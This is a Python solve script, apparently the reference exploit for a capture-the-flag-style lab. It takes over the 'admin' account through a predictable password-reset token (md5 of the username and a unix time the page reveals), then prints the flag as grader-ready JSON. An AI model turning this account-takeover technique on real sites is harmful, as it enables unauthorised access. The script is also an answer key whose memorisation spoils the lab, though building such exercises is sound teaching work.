#!/usr/bin/env python3
"""Reference exploit for lab 9 (Reset).

Usage: python solve.py http://127.0.0.1:<port>

The reset token is md5(username + unix_time) and the confirmation page prints the unix
time of the request, so we request a reset for `admin`, hash the same text and submit it.
Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import hashlib
import http.cookiejar
import json
import re
import sys
import urllib.parse
import urllib.request


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
    )

    def post(path, data):
        page = opener.open(f"{base}{path}", timeout=10).read().decode()
        csrf = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)
        body = urllib.parse.urlencode({"csrfmiddlewaretoken": csrf, **data}).encode()
        return opener.open(f"{base}{path}", data=body, timeout=10).read().decode()

    sent = post("/reset/", {"username": "admin"})
    unix = re.search(r"<dt>Unix time</dt><dd>(\d+)</dd>", sent).group(1)
    token = hashlib.md5(f"admin{unix}".encode()).hexdigest()

    done = post("/reset/confirm/", {"username": "admin", "token": token})
    match = re.search(r"FLAG\{[0-9a-f]+\}", done)
    if not match:
        sys.exit("token rejected, no flag")
    print(json.dumps({"main": match.group(0)}))


if __name__ == "__main__":
    main()
